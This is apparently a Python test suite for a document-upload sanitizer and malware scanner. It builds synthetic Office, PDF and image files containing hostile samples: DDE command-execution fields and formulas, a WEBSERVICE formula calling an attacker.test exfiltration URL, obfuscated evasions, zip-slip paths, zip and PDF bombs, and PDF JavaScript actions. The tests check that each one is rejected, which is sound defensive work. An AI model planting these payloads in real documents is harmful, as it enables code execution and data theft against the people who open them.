"""Validação estrita de DOCX, PPTX, XLSX e texto puro, com pacotes sintéticos montados em memória."""

import time
import tracemalloc
import warnings
import zipfile
from contextlib import suppress
from io import BytesIO

import pytest
from PIL import Image

from api.modules.materials import office
from api.modules.materials.sanitize import InvalidFile, sanitize, sniff

CONTENT_TYPES = (
    b'<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
    b'<Default Extension="xml" ContentType="application/xml"/></Types>'
)
RELS = (
    b'<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
    b'<Relationship Id="r1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>'
    b"</Relationships>"
)
CORE = (
    b'<?xml version="1.0"?><cp:coreProperties xmlns:cp="x" xmlns:dc="y">'
    b"<dc:creator>Fulana de Tal</dc:creator><cp:lastModifiedBy>Outra Pessoa</cp:lastModifiedBy></cp:coreProperties>"
)
MAIN = {
    office.DOCX: "word/document.xml",
    office.XLSX: "xl/workbook.xml",
    office.PPTX: "ppt/presentation.xml",
}


def pacote(
    mime=office.DOCX, extra=None, conteudo=b"<root>texto</root>", types=CONTENT_TYPES
):
    saida = BytesIO()
    with zipfile.ZipFile(saida, "w", zipfile.ZIP_DEFLATED) as arquivo:
        arquivo.writestr("[Content_Types].xml", types)
        arquivo.writestr("_rels/.rels", RELS)
        arquivo.writestr("docProps/core.xml", CORE)
        arquivo.writestr(MAIN[mime], conteudo)
        for nome, dados in (extra or {}).items():
            arquivo.writestr(nome, dados)
    return saida.getvalue()


def nomes(dados):
    with zipfile.ZipFile(BytesIO(dados)) as arquivo:
        return arquivo.namelist()


@pytest.mark.parametrize("mime", [office.DOCX, office.XLSX, office.PPTX])
def test_detecta_o_formato_pelo_pacote_e_aceita(mime):
    dados = pacote(mime)
    assert sniff(dados, "qualquer.bin") == mime
    limpo = sanitize(dados, mime)
    assert MAIN[mime] in nomes(limpo)
    assert nomes(limpo)[0] == "[Content_Types].xml"


def test_metadados_de_autoria_sao_esvaziados_e_o_pacote_e_deterministico():
    dados = pacote()
    limpo = sanitize(dados, office.DOCX)
    with zipfile.ZipFile(BytesIO(limpo)) as arquivo:
        core = arquivo.read("docProps/core.xml")
        assert b"Fulana" not in core and b"Outra Pessoa" not in core
        assert {i.date_time for i in arquivo.infolist()} == {(1980, 1, 1, 0, 0, 0)}
    assert sanitize(dados, office.DOCX) == limpo


def test_zip_comum_ou_ambiguo_ou_corrompido_nao_e_office():
    saida = BytesIO()
    with zipfile.ZipFile(saida, "w") as arquivo:
        arquivo.writestr("a.txt", "x")
    assert sniff(saida.getvalue(), "x.docx") is None
    duplo = BytesIO()
    with zipfile.ZipFile(duplo, "w") as arquivo:
        arquivo.writestr("[Content_Types].xml", CONTENT_TYPES)
        arquivo.writestr("word/document.xml", "<a/>")
        arquivo.writestr("xl/workbook.xml", "<a/>")
    assert sniff(duplo.getvalue(), "x.docx") is None
    assert sniff(b"PK\x03\x04quebrado", "x.docx") is None


def test_extensao_nao_decide_o_tipo():
    assert sniff(pacote(office.XLSX), "planilha.docx") == office.XLSX
    with pytest.raises(InvalidFile):
        sanitize(pacote(office.XLSX), office.DOCX)


@pytest.mark.parametrize(
    "parte",
    [
        "word/vbaProject.bin",
        "xl/vbaProject.bin",
        "word/embeddings/oleObject1.bin",
        "ppt/embeddings/pacote.xlsx",
        "word/activeX/activeX1.xml",
        "xl/externalLinks/externalLink1.xml",
        "xl/connections.xml",
        "xl/queryTables/queryTable1.xml",
        "customUI/customUI.xml",
        "word/media/arquivo.exe",
        "word/media/script.js",
    ],
)
def test_macros_objetos_embutidos_e_executaveis_sao_recusados(parte):
    with pytest.raises(InvalidFile):
        sanitize(pacote(extra={parte: b"x"}), office.DOCX)


def test_tipo_de_conteudo_com_macro_e_recusado():
    tipos = CONTENT_TYPES.replace(
        b"</Types>",
        b'<Override PartName="/word/document.xml" ContentType="application/vnd.ms-word.document.macroEnabled.main+xml"/></Types>',
    )
    with pytest.raises(InvalidFile):
        sanitize(pacote(types=tipos), office.DOCX)


def relacao(tipo, destino, externo=True):
    modo = ' TargetMode="External"' if externo else ""
    return (
        '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
        f'<Relationship Id="r9" Type="{tipo}" Target="{destino}"{modo}/></Relationships>'
    ).encode()


BASE = "http://schemas.openxmlformats.org/officeDocument/2006/relationships/"


@pytest.mark.parametrize(
    "tipo",
    ["oleObject", "attachedTemplate", "frame", "externalLink", "image", "subDocument"],
)
def test_vinculo_externo_que_busca_conteudo_e_recusado(tipo):
    extra = {
        "word/_rels/document.xml.rels": relacao(BASE + tipo, "http://exemplo.test/x")
    }
    with pytest.raises(InvalidFile):
        sanitize(pacote(extra=extra), office.DOCX)


def test_link_de_hipertexto_comum_e_aceito_e_interno_tambem():
    extra = {
        "word/_rels/document.xml.rels": relacao(BASE + "hyperlink", "https://unb.br/"),
        "word/_rels/header1.xml.rels": relacao(
            BASE + "image", "media/a.png", externo=False
        ),
    }
    assert sanitize(pacote(extra=extra), office.DOCX)


@pytest.mark.parametrize(
    "xml",
    [
        b'<!DOCTYPE a [<!ENTITY x "y">]><a>&x;</a>',
        b'<!ENTITY lol "lol"><a/>',
    ],
)
def test_doctype_e_entidades_xml_sao_recusados(xml):
    with pytest.raises(InvalidFile):
        sanitize(pacote(conteudo=xml), office.DOCX)


@pytest.mark.parametrize(
    "xml",
    [
        b"<w:p><w:instrText> DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe </w:instrText></w:p>",
        b'<w:fldSimple w:instr=" INCLUDETEXT &quot;http://x/y&quot; "/>',
        b'<w:fldSimple w:instr="LINK Excel.Sheet.8 c:\\\\a.xls"/>',
    ],
)
def test_campos_do_word_que_executam_ou_buscam_sao_recusados(xml):
    with pytest.raises(InvalidFile):
        sanitize(pacote(conteudo=xml), office.DOCX)


def test_campo_comum_do_word_continua_aceito():
    xml = b'<w:p><w:instrText> PAGE </w:instrText><w:fldSimple w:instr="DATE"/></w:p>'
    assert sanitize(pacote(conteudo=xml), office.DOCX)


def test_formula_dde_do_excel_e_recusada_e_formula_comum_nao():
    with pytest.raises(InvalidFile):
        sanitize(
            pacote(office.XLSX, conteudo=b"<c><f>cmd|'/c calc'!A1</f></c>"), office.XLSX
        )
    for formula in (
        b'<c><f>WEBSERVICE("http://attacker.test/exfil")</f></c>',
        b'<c><f>FILTERXML(WEBSERVICE("https://x.test"), "//a")</f></c>',
        b'<c><f>RTD("progid",,"topic")</f></c>',
    ):
        with pytest.raises(InvalidFile):
            sanitize(pacote(office.XLSX, conteudo=formula), office.XLSX)
    assert sanitize(
        pacote(office.XLSX, conteudo=b"<c><f>SUM(A1:A9)</f></c>"), office.XLSX
    )


@pytest.mark.parametrize(
    "xml",
    [
        # o campo partido em trechos, como o próprio Word grava
        (
            b'<w:p><w:fldChar w:fldCharType="begin"/><w:instrText> DDE</w:instrText>'
            b"<w:instrText>AUTO cmd </w:instrText></w:p>"
        ),
        b"<w:p><w:instrText> &#68;&#68;&#69;AUTO cmd </w:instrText></w:p>",
        b"<w:p><w:instrText><![CDATA[DDEAUTO cmd]]></w:instrText></w:p>",
        b"<w:fldSimple w:instr='INCLUDETEXT x'/>",
        b"<z:p><z:instrText>INCLUDEPICTURE x</z:instrText></z:p>",
        "<w:p><w:instrText>DDEAUTO cmd</w:instrText></w:p>".encode("utf-16"),
        b'<?xml version="1.0" encoding="utf-7"?><a/>',
        b"<a><b></a>",
    ],
)
def test_campo_disfarcado_do_word_tambem_e_recusado(xml):
    with pytest.raises(InvalidFile):
        sanitize(pacote(conteudo=xml), office.DOCX)


@pytest.mark.parametrize(
    "xml",
    [
        b"<c><f>cmd&#124;'/c calc'!A1</f></c>",
        b"<c><f><![CDATA[cmd|'/c calc'!A1]]></f></c>",
        b"<x:c><x:f>cmd|'/c calc'!A1</x:f></x:c>",
        b'<c><f>cmd|"/c calc"!A1</f></c>',
        b"<definedName name='a'>cmd|'/c calc'!A1</definedName>",
        b"<c><f>WEB<!-- -->SERVICE(A1)</f></c>",
    ],
)
def test_formula_disfarcada_do_excel_tambem_e_recusada(xml):
    with pytest.raises(InvalidFile):
        sanitize(pacote(office.XLSX, conteudo=xml), office.XLSX)


def test_vinculo_externo_entre_aspas_simples_tambem_e_recusado():
    vinculo = relacao(BASE + "attachedTemplate", "http://exemplo.test/x").replace(
        b'TargetMode="External"', b"TargetMode='External'"
    )
    with pytest.raises(InvalidFile):
        sanitize(pacote(extra={"word/_rels/settings.xml.rels": vinculo}), office.DOCX)


def test_texto_entre_aspas_nao_e_confundido_com_comando():
    endereco = (
        b'<w:p><w:instrText> HYPERLINK "https://unb.br/link/import" </w:instrText>'
        b'<w:fldSimple w:instr=" HYPERLINK &quot;https://unb.br/link&quot; "/></w:p>'
    )
    assert sanitize(pacote(conteudo=endereco), office.DOCX)
    junta = b'<c><f>A1&amp;" | "&amp;Notas!B2</f></c>'
    assert sanitize(pacote(office.XLSX, conteudo=junta), office.XLSX)


@pytest.mark.parametrize(
    ("parte", "xml"),
    [
        ("xl/_rels/workbook.xml.rels", b"<Relationship " * 10_000),
        ("xl/worksheets/sheet1.xml", b"<a><f>" + b"|" * 300_000 + b"</f></a>"),
        ("xl/sharedStrings.xml", b"<sst>" + b"<si></si >" * 40_000 + b"</sst>"),
        ("xl/worksheets/sheet1.xml", b"<s>" + b"<row></row >" * 40_000 + b"</s>"),
        ("xl/worksheets/sheet1.xml", b"<a>" * 200_000),
    ],
    ids=["relacao", "barras", "textos", "linhas", "aninhado"],
)
def test_documento_feito_para_travar_e_conferido_depressa(monkeypatch, parte, xml):
    from api.modules.materials.text import extract

    monkeypatch.setattr(office, "_MAX_RATIO", 10**9)
    dados = pacote(office.XLSX, extra={parte: xml})
    inicio = time.perf_counter()
    with suppress(InvalidFile):
        sanitize(dados, office.XLSX)
    extract(dados, office.XLSX)
    assert time.perf_counter() - inicio < 3


def test_scanner_rejeita_openaction_e_aa_perigosos_em_pdf_e_relata_saude_clamav(
    monkeypatch,
):
    import asyncio

    from pypdf import PdfWriter
    from pypdf.generic import DictionaryObject, NameObject, TextStringObject

    from api.core.config import settings
    from api.modules.materials import av, scanner

    writer = PdfWriter()
    writer.add_blank_page(width=200, height=200)
    writer._root_object[NameObject("/OpenAction")] = DictionaryObject(
        {
            NameObject("/S"): NameObject("/URI"),
            NameObject("/URI"): TextStringObject("javascript:alert(1)"),
        }
    )
    buf = BytesIO()
    writer.write(buf)
    with pytest.raises(scanner.ScanRejected) as erro:
        scanner.scan_raw(buf.getvalue(), "application/pdf")
    assert erro.value.reason_code == "pdf_dangerous_uri"

    monkeypatch.setattr(settings, "clamav_host", None)
    assert asyncio.run(av.health()) == {"configured": False, "state": "disabled"}

    monkeypatch.setattr(settings, "clamav_host", "127.0.0.1")

    class _Reader:
        async def readuntil(self, _sep):
            return b"PONG\x00"

    class _Writer:
        def write(self, _data):
            pass

        async def drain(self):
            pass

        def close(self):
            pass

        async def wait_closed(self):
            pass

    async def _ok(_host, _port):
        return _Reader(), _Writer()

    monkeypatch.setattr(av.asyncio, "open_connection", _ok)
    assert asyncio.run(av.health())["state"] == "healthy"


@pytest.mark.parametrize("nome", ["../fora.xml", "/abs.xml", "c:/x.xml"])
def test_caminhos_perigosos_dentro_do_zip_sao_recusados(nome):
    with pytest.raises(InvalidFile):
        sanitize(pacote(extra={nome: b"<a/>"}), office.DOCX)


def test_nomes_repetidos_sao_recusados():
    saida = BytesIO()
    with warnings.catch_warnings():
        warnings.simplefilter("ignore")
        with zipfile.ZipFile(saida, "w") as arquivo:
            arquivo.writestr("[Content_Types].xml", CONTENT_TYPES)
            arquivo.writestr("word/document.xml", "<a/>")
            arquivo.writestr("word/document.xml", "<b/>")
    with pytest.raises(InvalidFile):
        sanitize(saida.getvalue(), office.DOCX)


def test_arquivo_bomba_por_taxa_de_compressao_e_recusado():
    zeros = b"0" * (3 * 1024 * 1024)
    with pytest.raises(InvalidFile, match="bomba"):
        sanitize(pacote(extra={"word/media/grande.xml": zeros}), office.DOCX)


def test_partes_demais_e_senha_sao_recusadas():
    muitos = {f"word/p{i}.xml": b"<a/>" for i in range(office._MAX_ENTRIES + 1)}
    with pytest.raises(InvalidFile, match="partes demais"):
        sanitize(pacote(extra=muitos), office.DOCX)
    dados = bytearray(pacote())
    # liga o bit "criptografado" na primeira entrada (cabeçalho local e diretório central)
    for assinatura, deslocamento in ((b"PK\x03\x04", 6), (b"PK\x01\x02", 8)):
        posicao = dados.find(assinatura)
        dados[posicao + deslocamento] |= 0x1
    with pytest.raises(InvalidFile):
        sanitize(bytes(dados), office.DOCX)


def test_texto_puro_so_com_extensao_txt_utf8_e_sem_controle():
    assert sniff("olá, mundo\n".encode(), "notas.txt") == office.TEXT
    assert sniff(b"texto", "notas.md") is None
    assert sniff(b"texto", "notas") is None
    assert sniff(b"", "vazio.txt") is None
    assert sniff(b"\xff\xfe\x00", "bin.txt") is None
    assert sniff(b"a\x00b", "nulo.txt") is None
    assert sniff(b"a\x1b[31mb", "ansi.txt") is None
    assert sniff(b"x" * (office.MAX_TEXT_BYTES + 1), "grande.txt") is None


def test_texto_e_normalizado_para_utf8_com_quebra_de_linha_unica():
    bruto = b"\xef\xbb\xbflinha 1\r\nlinha 2\rlinha 3\n"
    assert sanitize(bruto, office.TEXT) == b"linha 1\nlinha 2\nlinha 3\n"


def test_nao_altera_pdf_e_imagem_existentes():
    assert sniff(b"%PDF-1.7\n", "a.txt") == "application/pdf"
    assert sniff(b"\x89PNG\r\n\x1a\n" + b"0" * 20, "a.txt") == "image/png"


def test_nome_com_barra_invertida_nao_e_aceito():
    # o zipfile do Windows converte "\\" ao ler; em outros sistemas o nome chegaria assim
    assert office._name_ok("a\\b.xml") is False
    assert office._name_ok("word/document.xml") is True


def test_scanner_rejeita_eicar_executaveis_scripts_e_primitivas_perigosas():
    from api.modules.materials import scanner

    eicar = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
    with pytest.raises(scanner.ScanRejected) as erro_eicar:
        scanner.scan_raw(eicar, office.TEXT)
    assert erro_eicar.value.engine == "yara-x"
    assert erro_eicar.value.reason_code == "eicar_signature"

    pe = b"MZ" + b"\x90" * 60 + b"PE\x00\x00" + b"\x00" * 20
    with pytest.raises(scanner.ScanRejected) as erro_pe:
        scanner.scan_raw(pe, None)
    assert erro_pe.value.reason_code == "executable_payload"
    assert erro_pe.value.status_code == 415

    svg_xss = b'<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>'
    with pytest.raises(scanner.ScanRejected) as erro_xss:
        scanner.scan_raw(svg_xss, office.TEXT)
    assert erro_xss.value.reason_code == "script_stager"

    pdf_xfa = b"%PDF-1.7\n1 0 obj<</XFA (x)>>endobj\n"
    with pytest.raises(scanner.ScanRejected) as erro_pdf:
        scanner.scan_raw(pdf_xfa, "application/pdf")
    assert erro_pdf.value.reason_code == "pdf_exploit_primitive"

    # Documento limpo passa sem falsos positivos
    limpo = pacote(office.DOCX)
    scanner.scan_raw(limpo, office.DOCX)
    scanner.verify_clean(limpo, office.DOCX)


def test_scanner_recusa_office_criptografado_sem_erro_interno():
    from api.modules.materials import scanner

    dados = bytearray(pacote())
    for assinatura, deslocamento in ((b"PK\x03\x04", 6), (b"PK\x01\x02", 8)):
        posicao = dados.find(assinatura)
        dados[posicao + deslocamento] |= 1
    with pytest.raises(scanner.ScanRejected) as erro:
        scanner.scan_raw(bytes(dados), office.DOCX)
    assert erro.value.status_code == 422


def test_scanner_bloqueia_entrada_duplicada_e_zip_bomb_com_tamanho_adulterado(
    monkeypatch,
):
    import struct
    import warnings

    from api.modules.materials import scanner

    eicar = (
        b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR" + b"-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
    )
    duplicado = BytesIO()
    with warnings.catch_warnings():
        warnings.simplefilter("ignore")
        with zipfile.ZipFile(duplicado, "w", zipfile.ZIP_DEFLATED) as arquivo:
            arquivo.writestr("[Content_Types].xml", CONTENT_TYPES)
            arquivo.writestr("word/document.xml", eicar)
            arquivo.writestr("word/document.xml", b"<w:document/>")
    with pytest.raises(scanner.ScanRejected):
        scanner.scan_raw(duplicado.getvalue(), office.DOCX)

    monkeypatch.setattr(scanner, "_MAX_SCAN_ENTRY_BYTES", 1024)
    bomba = bytearray(pacote(extra={"word/grande.xml": b"A" * 65536}))
    # Adultera uncompressed_size nos cabeçalhos ZIP para parecer apenas 10 bytes.
    for assinatura, offset in ((b"PK\x03\x04", 22), (b"PK\x01\x02", 24)):
        pos = 0
        while (idx := bomba.find(assinatura, pos)) != -1:
            if struct.unpack_from("<I", bomba, idx + offset)[0] == 65536:
                struct.pack_into("<I", bomba, idx + offset, 10)
            pos = idx + 4
    with pytest.raises(scanner.ScanRejected) as erro_bomba:
        scanner.scan_raw(bytes(bomba), office.DOCX)
    assert erro_bomba.value.reason_code == "zip_bomb"


def test_sanitizacao_remove_exif_gps_e_comentarios_de_autoria_em_docx_e_pdf():
    from pypdf import PdfReader, PdfWriter
    from pypdf.generic import (
        DictionaryObject,
        EncodedStreamObject,
        NameObject,
        NumberObject,
    )

    # JPEG sintético com segmento APP1 EXIF carregando identificação.
    img_buf = BytesIO()
    Image.new("RGB", (8, 8), (120, 140, 160)).save(img_buf, format="JPEG")
    raw_jpg = img_buf.getvalue()
    exif_payload = b"Exif\x00\x00AutorSecretoGPS"
    app1 = b"\xff\xe1" + (len(exif_payload) + 2).to_bytes(2, "big") + exif_payload
    jpg_com_exif = raw_jpg[:2] + app1 + raw_jpg[2:]

    docx_bruto = pacote(
        conteudo=(
            b'<?xml version="1.0"?><w:document>'
            b'<w:ins w:author="Gabriel Autor Real"><w:t>ok</w:t></w:ins>'
            b"</w:document>"
        ),
        extra={
            "word/comments.xml": b'<w:comments><w:comment w:author="Gabriel Autor Real">segredo</w:comment></w:comments>',
            "word/people.xml": b'<w15:people w15:author="Gabriel Autor Real"/>',
            "word/media/image1.jpg": jpg_com_exif,
        },
    )
    docx_limpo = sanitize(docx_bruto, office.DOCX)
    with zipfile.ZipFile(BytesIO(docx_limpo)) as zf:
        nomes = set(zf.namelist())
        assert "word/comments.xml" not in nomes
        assert "word/people.xml" not in nomes
        todo_conteudo = b"".join(zf.read(n) for n in nomes)
        assert b"Gabriel Autor Real" not in todo_conteudo
        assert b"AutorSecretoGPS" not in todo_conteudo
        assert b"Exif\x00\x00" not in zf.read("word/media/image1.jpg")

    # PDF com imagem JPEG embutida contendo EXIF/GPS e /PieceInfo na página.
    writer = PdfWriter()
    page = writer.add_blank_page(width=100, height=100)
    xobj = EncodedStreamObject()
    xobj._data = jpg_com_exif
    xobj.update(
        {
            NameObject("/Type"): NameObject("/XObject"),
            NameObject("/Subtype"): NameObject("/Image"),
            NameObject("/Width"): NumberObject(8),
            NameObject("/Height"): NumberObject(8),
            NameObject("/ColorSpace"): NameObject("/DeviceRGB"),
            NameObject("/BitsPerComponent"): NumberObject(8),
            NameObject("/Filter"): NameObject("/DCTDecode"),
        }
    )
    xobj_ref = writer._add_object(xobj)
    page[NameObject("/Resources")] = writer._add_object(
        DictionaryObject(
            {NameObject("/XObject"): DictionaryObject({NameObject("/Im0"): xobj_ref})}
        )
    )
    page[NameObject("/PieceInfo")] = writer._add_object(
        DictionaryObject({NameObject("/Private"): NameObject("/GabrielAutorPDF")})
    )
    pdf_buf = BytesIO()
    writer.write(pdf_buf)
    assert b"AutorSecretoGPS" in pdf_buf.getvalue()

    pdf_limpo = sanitize(pdf_buf.getvalue(), "application/pdf")
    assert b"AutorSecretoGPS" not in pdf_limpo
    assert b"GabrielAutorPDF" not in pdf_limpo
    assert len(PdfReader(BytesIO(pdf_limpo)).pages) == 1


def _planilha(celulas: str, textos: tuple[str, ...] = ()) -> bytes:
    compartilhados = "".join(f"<si><t>{texto}</t></si>" for texto in textos)
    return pacote(
        office.XLSX,
        {
            "xl/worksheets/sheet1.xml": f"<worksheet><sheetData>{celulas}</sheetData></worksheet>",
            "xl/sharedStrings.xml": f"<sst>{compartilhados}</sst>",
        },
    )


def _achados(dados: bytes) -> list[str]:
    from api.modules.community.personal_data import (
        PersonalDataRules,
        find_personal_data,
    )
    from api.modules.materials.text import extract

    limpo = sanitize(dados, office.XLSX)
    return find_personal_data(
        PersonalDataRules().for_files(), extract(limpo, office.XLSX)
    ).formats


def test_planilha_com_matricula_nas_celulas_e_barrada():
    lista = _planilha(
        '<row r="1"><c r="A1" t="s"><v>0</v></c><c r="B1" t="s"><v>1</v></c><c r="C1" t="s"><v>2</v></c></row>'
        '<row r="2"><c r="A2" t="s"><v>3</v></c><c r="B2"><v>251000000</v></c><c r="C2"><v>8.5</v></c></row>',
        ("Nome do estudante da turma", "Matrícula", "Nota final", "Fulana de Tal"),
    )
    assert _achados(lista) == ["reg_labeled"]
    embutido = _planilha(
        '<row r="1"><c r="A1" t="inlineStr"><is><t>CPF: 123.456.789-09</t></is></c></row>'
    )
    assert "cpf_formatted" in _achados(embutido)


@pytest.mark.parametrize("indice", ["²", "9" * 5000, "-1"])
def test_celula_malfeita_nao_esconde_o_resto_da_planilha(indice):
    celulas = (
        f'<row r="1"><c r="A1" t="s"><v>{indice}</v></c>'
        '<c r="B1" t="inlineStr"><is><t>CPF: 123.456.789-09</t></is></c ></row >'
    )
    assert "cpf_formatted" in _achados(_planilha(celulas, ("a", "b")))


def test_celulas_que_repetem_um_texto_enorme_nao_enchem_a_memoria():
    from api.modules.materials.text import extract

    celulas = "".join(f'<c r="A{n}" t="s"><v>0</v></c>' for n in range(400))
    dados = _planilha(f'<row r="1">{celulas}</row>', ("a" * 300_000,))
    tracemalloc.start()
    extract(dados, office.XLSX)
    _, pico = tracemalloc.get_traced_memory()
    tracemalloc.stop()
    assert pico < 30 * 1024 * 1024


def test_planilha_de_notas_sem_identificacao_passa():
    notas = _planilha(
        '<row r="1"><c r="A1" t="s"><v>0</v></c><c r="B1" t="s"><v>1</v></c></row>'
        '<row r="2"><c r="A2"><v>1</v></c><c r="B2"><v>7.5</v></c></row>'
        '<row r="3"><c r="A3"><v>2</v></c><c r="B3"><v>8.0</v></c></row>'
        '<row r="4"><c r="A4"><v>3</v></c><c r="B4"><v>9.5</v></c></row>',
        ("Matrícula", "Nota"),
    )
    assert _achados(notas) == []


@pytest.mark.parametrize("disfarce", ["TIFF", "BMP", "GIF", "PNG"])
@pytest.mark.parametrize("mime", ["image/jpeg", "image/webp"])
def test_imagem_so_passa_pelo_decodificador_do_tipo_declarado(disfarce, mime):
    saida = BytesIO()
    Image.new("RGB", (4, 4), "red").save(saida, format=disfarce)
    with pytest.raises(InvalidFile):
        sanitize(saida.getvalue(), mime)


def _montar_pdf(objetos: list[bytes], root_num: int = 1) -> bytes:
    buf = bytearray(b"%PDF-1.4\n")
    offsets = [0]
    for i, obj in enumerate(objetos, 1):
        offsets.append(len(buf))
        buf.extend(f"{i} 0 obj\n".encode() + obj + b"\nendobj\n")
    xref = len(buf)
    buf.extend(f"xref\n0 {len(objetos) + 1}\n0000000000 65535 f \n".encode())
    for off in offsets[1:]:
        buf.extend(f"{off:010d} 00000 n \n".encode())
    buf.extend(
        f"trailer\n<< /Size {len(objetos) + 1} /Root {root_num} 0 R >>\n"
        f"startxref\n{xref}\n%%EOF\n".encode()
    )
    return bytes(buf)


def test_pdf_circular_e_recusado_sem_excecao_crua():
    from api.modules.materials import scanner

    pdf = _montar_pdf(
        [
            b"<< /Type /Catalog /Pages 2 0 R >>",
            b"<< /Type /Pages /Kids [2 0 R] /Count 1 >>",
        ]
    )
    with pytest.raises(scanner.ScanRejected) as erro:
        scanner.scan_raw(pdf, "application/pdf")
    assert erro.value.reason_code == "pdf_corrupted"
    with pytest.raises(InvalidFile):
        sanitize(pdf, "application/pdf")


def test_pdf_bomba_flate_e_referencias_repetidas_sao_recusados_depressa():
    import zlib

    from api.modules.materials import scanner

    bomba = zlib.compress(b" " * (50 * 1024 * 1024))
    objetos = [
        b"<< /Type /Catalog /Pages 2 0 R >>",
        b"<< /Type /Pages /Kids ["
        + b" ".join(f"{i + 3} 0 R".encode() for i in range(100))
        + b"] /Count 100 >>",
    ]
    for _ in range(100):
        objetos.append(
            b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 103 0 R >>"
        )
    objetos.append(
        f"<< /Filter /FlateDecode /Length {len(bomba)} >>\nstream\n".encode()
        + bomba
        + b"\nendstream"
    )
    pdf_bomba = _montar_pdf(objetos)
    inicio = time.perf_counter()
    with pytest.raises(scanner.ScanRejected) as erro:
        scanner.scan_raw(pdf_bomba, "application/pdf")
    assert erro.value.reason_code == "pdf_bomb"
    assert time.perf_counter() - inicio < 0.5
    with pytest.raises(InvalidFile, match="descompress"):
        sanitize(pdf_bomba, "application/pdf")

    refs = b" ".join([b"4 0 R"] * 501)
    chunk = zlib.compress(b"BT /F1 12 Tf (oi) Tj ET\n")
    pdf_refs = _montar_pdf(
        [
            b"<< /Type /Catalog /Pages 2 0 R >>",
            b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
            b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents ["
            + refs
            + b"] >>",
            f"<< /Filter /FlateDecode /Length {len(chunk)} >>\nstream\n".encode()
            + chunk
            + b"\nendstream",
        ]
    )
    with pytest.raises(scanner.ScanRejected) as erro_refs:
        scanner.scan_raw(pdf_refs, "application/pdf")
    assert erro_refs.value.reason_code == "pdf_bomb"


def test_pdf_com_javascript_hex_em_anotacao_e_recusado():
    from api.modules.materials import scanner

    pdf = _montar_pdf(
        [
            b"<< /Type /Catalog /Pages 2 0 R >>",
            b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
            b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Annots [4 0 R] >>",
            b"<< /Type /Annot /Subtype /Link /Rect [0 0 10 10] /A << /S /#4a#61#76#61#53#63#72#69#70#74 /#4a#53 (alert(1)) >> >>",
        ]
    )
    with pytest.raises(scanner.ScanRejected) as erro:
        scanner.scan_raw(pdf, "application/pdf")
    assert erro.value.reason_code == "pdf_forbidden_action"


def test_pdf_texto_repetido_nao_reextrai_o_mesmo_stream_em_varias_paginas(monkeypatch):
    import zlib

    from pypdf._page import PageObject

    from api.modules.materials.text import extract

    chamadas = 0
    original = PageObject.extract_text

    def contar(self, *args, **kwargs):
        nonlocal chamadas
        chamadas += 1
        return original(self, *args, **kwargs)

    monkeypatch.setattr(PageObject, "extract_text", contar)
    pesado = zlib.compress(b"BT /F1 12 Tf " + b"() Tj " * 300_000 + b"ET\n")
    objetos = [
        b"<< /Type /Catalog /Pages 2 0 R >>",
        b"<< /Type /Pages /Kids ["
        + b" ".join(f"{i + 4} 0 R".encode() for i in range(100))
        + b"] /Count 100 >>",
        b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>",
    ]
    for _ in range(100):
        objetos.append(
            b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << /Font << /F1 3 0 R >> >> /Contents 104 0 R >>"
        )
    objetos.append(
        f"<< /Filter /FlateDecode /Length {len(pesado)} >>\nstream\n".encode()
        + pesado
        + b"\nendstream"
    )
    pdf = _montar_pdf(objetos)
    inicio = time.perf_counter()
    assert extract(pdf, "application/pdf") == ""
    assert chamadas == 1
    assert time.perf_counter() - inicio < 10


def test_pdf_legitimo_com_texto_passa_varredura_sanitizacao_e_extracao():
    import zlib

    from api.modules.materials import scanner
    from api.modules.materials.text import extract

    stream = zlib.compress(b"BT /F1 12 Tf (CPF: 123.456.789-09) Tj ET\n")
    pdf = _montar_pdf(
        [
            b"<< /Type /Catalog /Pages 2 0 R >>",
            b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
            b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << /Font << /F1 4 0 R >> >> /Contents 5 0 R >>",
            b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>",
            f"<< /Filter /FlateDecode /Length {len(stream)} >>\nstream\n".encode()
            + stream
            + b"\nendstream",
        ]
    )
    scanner.scan_raw(pdf, "application/pdf")
    limpo = sanitize(pdf, "application/pdf")
    scanner.verify_clean(limpo, "application/pdf")
    assert "123.456.789-09" in extract(limpo, "application/pdf")
